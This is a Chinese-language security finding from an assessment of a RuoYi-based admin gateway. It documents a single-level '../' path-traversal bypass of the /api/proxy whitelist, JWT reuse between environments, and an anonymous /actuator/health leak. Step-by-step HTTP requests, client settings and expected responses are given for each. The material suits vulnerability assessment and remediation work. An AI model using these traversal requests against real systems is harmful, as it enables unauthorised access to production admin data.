# 生产 /api/proxy 路径归一化穿越绕过白名单 + /actuator/health 匿名信息泄露（RuoYi 系 officialadmin）

## 结论
生产后台网关 /api/proxy 的白名单校验只对**原始路径**做前缀匹配，未对归一化后的路径重新校验：单级 `../`（及等价编码）把非白名单前缀 `admin-api` 归一化到 `/api/admin-api/**` 直连路由，绕过 /api/proxy 白名单，携带任意有效 JWT 即可直达生产 admin-api 业务面（code:0 完整权限数据）。同源后端根上下文 /actuator/health 匿名（零凭据）泄露内部微服务名 ad-bff、服务发现 discovery=UP、Redis UP。双级 `../../` 逃逸在生产被网关 6001 拦截（与测试侧行为不同）；actuator env/configprops/beans/heapexport 等凭据端点全部 6003 不暴露，无 DB 直连凭据可取。

## 前置条件
- 任意有效 JWT token（跨环境同源 HS512 密钥，测试环境签发的 token 在生产 admin-api 有效——见「officialadmin 跨环境 JWT 重放」条目；无需在生产单独登录）。
- token 放请求头 `token:`（不是 Authorization，也不是 Bearer）。
- 客户端必须保持原始路径：curl 用 `--path-as-is`，python 用 `http.client`（默认不归一化）或 `skip_accept_encoding`；否则客户端会提前归一化掉 `../`，破坏 6000→code:0 的对照。

## 复现步骤与判据

### ① 白名单校验基线（证明 admin-api 非白名单前缀被拦）
```
GET /api/proxy/admin-api/system/menu/getPermissionInfo
Host: <生产admin域名>
token: <有效JWT>
```
判据：HTTP 200 `{"code":6000,"msg":"请求转发失败: {0}"}` —— admin-api 前缀不在 /api/proxy 白名单，被网关拦。

### ② 单级 ../ 归一化绕过白名单（核心）
```
GET /api/proxy/../admin-api/system/menu/getPermissionInfo
Host: <生产admin域名>
token: <有效JWT>
```
判据：HTTP 200 `{"code":0,"msg":"操作成功","data":{"permissions":["system:money","system:pay:list","system:adSupermarket","system:pay:createOrder","system:manager"]}}` —— 单级 ../ 归一化后把 admin-api 前缀纳入，绕过白名单直达生产 admin-api 业务面。

### ③ 归一化等价对照（证明 ../ 归一化到直连路由）
```
GET /api/admin-api/system/menu/getPermissionInfo
Host: <生产admin域名>
token: <有效JWT>
```
判据：HTTP 200 code:0（与②同）—— 证明 `/api/proxy/../admin-api` 实际归一化为 `/api/admin-api` 直连，而非 proxy 转发到别的上游。

### ④ 双级逃逸在生产被拦（与测试侧不同）
```
GET /api/proxy/../../actuator/env
Host: <生产admin域名>
```
判据：HTTP 200 `{"code":6001,"msg":"非法的请求路径"}` —— 双级 ../../ 逃逸在生产被网关拦截（测试侧行为不同，不可外推）。

### ⑤ /actuator/health 匿名信息泄露
```
GET /actuator/health
Host: <生产admin域名>
```
判据：HTTP 200 `{"code":0,"data":{"service":"ad-bff","discovery":"UP","redis":"UP","status":"UP"}}` —— 零凭据泄露内部微服务名 + 服务发现 + Redis 状态。

### ⑥ 凭据端点不暴露
```
GET /actuator/env   （同样试 configprops/beans/heapexport/threadexport/metrics/loggers/mappings/info）
Host: <生产admin域名>
```
判据：HTTP 200 `{"code":6003,"msg":"资源不存在","data":null}` —— 凭据端点不暴露，无 DB 直连凭据可取。

## 失败常见原因
- 客户端自动归一化了 ../（curl 未加 `--path-as-is`，或用了会归一化的 HTTP 库）→ 实际发出的路径已变成直连路径，看不到 6000 基线对照，误判为「无白名单」。
- token 已过期 → admin-api 侧 code:11 login.token.expired，回测试环境重登拿新 token（跨环境同源密钥，直接复用）。
- 若网关修复「对归一化后路径重新校验白名单」或收紧 admin-api 直连路由 → 单级 ../ 绕过失效；若 /actuator/health 被网关下掉 → 信息泄露部分失效。

## 边界
- 本条是白名单绕过 + 信息泄露（内部拓扑），未取得执行权限、未取 DB 凭据；资金/款项类 proxy 上游微服务在生产不可达（code:6000，见跨环境 JWT 条目）。
- 双级逃逸、actuator 凭据端点、SSRF 升级在生产侧均已证否，勿重复消耗。